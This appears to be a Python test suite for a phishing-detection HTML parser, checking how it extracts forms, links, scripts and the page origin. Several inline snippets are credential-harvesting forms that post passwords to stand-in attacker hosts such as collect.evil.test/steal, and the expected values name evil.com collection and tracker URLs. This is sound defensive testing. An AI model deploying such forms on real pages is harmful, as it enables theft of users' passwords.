from pathlib import Path

from core.pipeline import analyze_object
from parsers.html_parser import HtmlFeatures, parse_html

FIXTURES = Path(__file__).resolve().parent / "fixtures"
HTML_CROSS_DOMAIN_ACTION = "HTML_CROSS_DOMAIN_ACTION"


def _load(name: str) -> str:
    return (FIXTURES / name).read_text(encoding="utf-8")


def test_legit_page():
    f = parse_html(_load("legit_login.html"), "https://bank-secure.ru/online")
    assert f.errors == []
    assert f.title == "Банк - вход в личный кабинет"
    assert f.base_href == "https://bank-secure.ru/"
    assert f.doc_length > 0
    assert f.tag_count > 0
    assert f.page_origin == "https://bank-secure.ru"
    assert f.page_origin_source == "provided"

    # одна форма на свой домен, base href учтён при резолвинге относительного action
    assert len(f.forms) == 1
    form = f.forms[0]
    assert form.action == "/login"
    assert form.action_resolved == "https://bank-secure.ru/login"
    assert form.method == "POST"
    assert form.field_types == ["text", "hidden", "submit"]
    assert form.hidden_fields == ["csrf_token"]

    assert f.links == ["https://bank-secure.ru/support"]
    assert f.scripts_external == ["https://bank-secure.ru/static/app.js"]

    # iframe без src не попадает в список; мусорные a href="#" отфильтрованы
    assert f.iframes == []
    assert f.external_hosts == ["bank-secure.ru", "cdn.bank-secure.ru"]

    # слой 2: нейтрально для легитимной страницы
    assert f.cross_domain_action is False
    assert f.password_capture is False


def test_phish_page():
    f = parse_html(_load("phish_login.html"), "https://sberbank-clone.ru/login")
    assert f.errors == []
    assert f.page_origin == "https://sberbank-clone.ru"
    assert f.page_origin_source == "provided"

    # форма отправляет данные на домен, чужой для страницы, и собирает пароли
    assert f.cross_domain_action is True
    assert f.password_capture is True

    # meta refresh: редирект средствами HTML, регистр атрибутов не важен
    assert f.meta_refresh_delay == 2
    assert f.meta_refresh_url == "https://collect.evil.com/next"

    assert f.iframes == ["https://track.evil.com/pixel"]
    assert f.scripts_inline_count == 1
    assert f.scripts_external == ["https://assets.evil.com/tracker.js"]

    # mailto и javascript: не ссылки, в список links не попадают
    assert f.links == []


def test_broken_html_no_exception():
    # обрывки разметки не должны уронить разбор: контракт "никогда не падать"
    f = parse_html(_load("broken.html"))
    assert isinstance(f, HtmlFeatures)
    assert f.errors == []

    # форма стоит до мусора и сохранилась; она нейтральна: action пуст -> отправка на текущий URL
    assert len(f.forms) == 1
    assert f.forms[0].action == ""
    assert f.forms[0].action_resolved == ""

    # без base_url origin страницы неизвестен: cross_domain НЕ считается (не True по умолчанию!)
    assert f.cross_domain_action is False
    assert f.password_capture is True


def test_empty_html():
    f = parse_html("   ")
    assert f.errors == ["empty html"]
    assert f.forms == []
    assert f.title == ""
    assert f.doc_length == 0


def test_page_origin_from_base_href_without_base_url():
    html = """
    <html><head><base href="https://bank.example/login/"></head>
    <body><form action="https://collect.evil.test/steal">
    <input type="password" name="p"></form></body></html>
    """
    f = parse_html(html)
    assert f.page_origin == "https://bank.example"
    assert f.page_origin_source == "base_href"
    assert f.forms[0].action_resolved == "https://collect.evil.test/steal"
    assert f.cross_domain_action is True


def test_page_origin_from_canonical_without_base_url():
    html = """
    <html><head><link rel="canonical" href="https://shop.example.org/products/1"></head>
    <body><form action="https://collect.evil.test/steal">
    <input type="password" name="p"></form></body></html>
    """
    f = parse_html(html)
    assert f.page_origin == "https://shop.example.org"
    assert f.page_origin_source == "canonical"
    assert f.cross_domain_action is True


def test_page_origin_from_og_url_without_base_url():
    html = """
    <html><head><meta property="og:url" content="https://news.example.net/article"></head>
    <body><form action="https://collect.evil.test/steal">
    <input type="password" name="p"></form></body></html>
    """
    f = parse_html(html)
    assert f.page_origin == "https://news.example.net"
    assert f.page_origin_source == "og_url"
    assert f.cross_domain_action is True


def test_page_origin_inferred_from_repeated_absolute_links():
    html = """
    <html><body>
    <a href="https://site.example.org/one">one</a>
    <a href="https://site.example.org/two">two</a>
    <form action="https://collect.evil.test/steal">
    <input type="password" name="p"></form>
    </body></html>
    """
    f = parse_html(html)
    assert f.page_origin == "https://site.example.org"
    assert f.page_origin_source == "inferred"
    assert f.cross_domain_action is True


def test_relative_action_never_counts_as_cross_domain():
    html = """
    <html><head><link rel="canonical" href="https://bank.example/login"></head>
    <body><form action="/login"><input type="password" name="p"></form></body></html>
    """
    f = parse_html(html)
    assert f.page_origin_source == "canonical"
    assert f.forms[0].action_resolved == "/login"
    assert f.cross_domain_action is False


def test_fixture_verdicts_with_page_origin():
    legit = analyze_object(
        _load("legit_login.html").encode("utf-8"),
        "legit_login.html",
        "https://bank-secure.ru/online",
    )
    assert legit.verdict == "clean"
    assert HTML_CROSS_DOMAIN_ACTION not in [r.code for r in legit.reasons]

    phish = analyze_object(
        _load("phish_login.html").encode("utf-8"),
        "phish_login.html",
        "https://sberbank-clone.ru/login",
    )
    assert phish.verdict == "phishing"
    assert HTML_CROSS_DOMAIN_ACTION in [r.code for r in phish.reasons]
